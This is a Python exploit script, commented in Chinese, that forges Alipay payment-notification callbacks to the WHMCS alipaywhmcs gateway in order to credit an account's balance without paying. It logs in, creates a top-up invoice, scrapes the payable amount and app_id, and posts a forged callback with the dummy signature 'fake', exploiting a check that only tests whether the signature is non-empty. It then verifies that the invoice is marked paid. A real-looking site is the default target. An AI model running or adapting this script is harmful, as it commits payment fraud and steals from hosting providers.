#!/usr/bin/env python3
"""WHMCS alipaywhmcs 回调伪造 -> 指定账号充值（一条龙 + 三验）

用法:
    WHMCS_BASE=https://target.tld \
    WHMCS_PROXY=http://127.0.0.1:7890 \
    python3 whmcs_charge.py <email> <password> <amount>

前提（缺一项就 400 fail，见 references/payment-callback-forgery.md）:
  1. sign 只判非空 -> 填任意非空值
  2. total_amount 必须等于发票应付总额（含手续费），脚本从 biz_content 自动取
  3. 必须提交完整 notify 字段集（本脚本已内置）

成功判据为三验齐：响应 success + 发票已付款 + 余额到账。
"""
import requests, re, sys, json, html, uuid, time, os, urllib3
urllib3.disable_warnings()

B = os.environ.get("WHMCS_BASE", "https://efanyun.net").rstrip("/")
CB = B + "/modules/gateways/callback/alipay_callback.php"
_proxy = os.environ.get("WHMCS_PROXY", "http://127.0.0.1:7890")
P = {"http": _proxy, "https": _proxy} if _proxy else {}
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

if len(sys.argv) < 4:
    sys.exit(__doc__)
email, pwd, amount = sys.argv[1], sys.argv[2], sys.argv[3]

s = requests.Session(); s.proxies = P; s.verify = False
s.headers.update({"User-Agent": UA, "Accept-Language": "zh-CN,zh;q=0.9"})


def login():
    r = None
    for _ in range(6):
        r = s.get(B + "/index.php/login", timeout=25)
        if r.status_code == 200 and "login-form" in r.text:
            break
    tok = re.search(r'name="token" value="([0-9a-f]+)"', r.text).group(1)
    r = s.post(B + "/index.php/login",
               data={"token": tok, "username": email, "password": pwd, "rememberme": "on"},
               timeout=40, headers={"Referer": B + "/index.php/login"})
    ok = "logout.php" in r.text or "退出账户" in r.text
    print(f"[login] {email} -> {r.status_code} {'OK' if ok else 'FAIL'} len={len(r.text)}")
    return ok


def bal():
    r = s.get(B + "/clientarea.php", timeout=30)
    m = re.search(r'余额为：￥([\d.]+)', r.text)
    return m.group(1) if m else "?"


def payload(iid, amt, app_id):
    now = time.strftime("%Y-%m-%d %H:%M:%S")
    return {
        "notify_time": now, "notify_type": "trade_status_sync",
        "notify_id": str(uuid.uuid4()),
        "app_id": app_id, "charset": "utf-8", "version": "1.0",
        "sign_type": "RSA2", "sign": "fake",
        "trade_no": time.strftime("%Y%m%d") + "220014" + str(int(time.time()))[-6:] + str(uuid.uuid4().int)[:8],
        "out_trade_no": str(iid), "trade_status": "TRADE_SUCCESS",
        "total_amount": amt, "receipt_amount": amt, "invoice_amount": amt, "buyer_pay_amount": amt,
        "point_amount": "0.00", "refund_fee": "0.00",
        "subject": f"账单编号 #{iid}",
        "gmt_create": now, "gmt_payment": now,
        "gmt_refund": "", "gmt_close": "",
        "fund_bill_list": json.dumps([{"amount": amt, "fundChannel": "ALIPAYACCOUNT"}]),
        "seller_id": "2088000000000000", "buyer_id": "2088100000000000",
        "buyer_logon_id": "tes***@test.com",
        "passback_params": "", "voucher_detail_list": "[]",
    }


if not login():
    sys.exit("login failed")
print(f"[balance] before = {bal()}")

# 1) 造充值票
r = s.get(B + "/clientarea.php?action=addfunds", timeout=30)
tk = re.findall(r'name="token" value="([0-9a-f]{20,})"', r.text)[0]
r = s.post(B + "/clientarea.php?action=addfunds", data={"token": tk, "amount": amount}, timeout=40)
ids = sorted(set(re.findall(r'viewinvoice\.php\?id=(\d+)', r.text)))
if not ids:
    print("[!] 未生成发票，页面提示:", re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', r.text))[:300])
    sys.exit("no invoice")
iid = ids[-1]
print(f"[invoice] #{iid} (充值本金 {amount})")

# 2) 取应付总额（含手续费）+ app_id —— 发票网关先切回目标网关
s.post(B + f"/viewinvoice.php?id={iid}", data={"gateway": "alipaywhmcs"}, timeout=30)
r = s.get(B + f"/viewinvoice.php?id={iid}", timeout=30)
m = re.search(r'name="biz_content" value="([^"]+)"', r.text)
amt = json.loads(html.unescape(m.group(1)))["total_amount"] if m else None
app = re.search(r'name="app_id" value="([^"]+)"', r.text)
app_id = app.group(1) if app else ""
print(f"[payable] {amt}  app_id={app_id}")
if not amt:
    sys.exit("no payable amount (发票页没有 alipaysubmit 表单？) ")

# 3) 伪造回调
rc = s.post(CB, data=payload(iid, amt, app_id), timeout=30)
print(f"[callback] {rc.status_code} {rc.text.strip()[:20]}")

# 4) 三验
r = s.get(B + f"/viewinvoice.php?id={iid}", timeout=30)
paid = "已付款" in r.text
print(f"[verify] invoice_paid={paid} balance={bal()}")
print(json.dumps({"email": email, "invoice": iid, "amount": amount, "payable": amt,
                  "resp": rc.text.strip(), "paid": paid, "balance": bal()}, ensure_ascii=False))
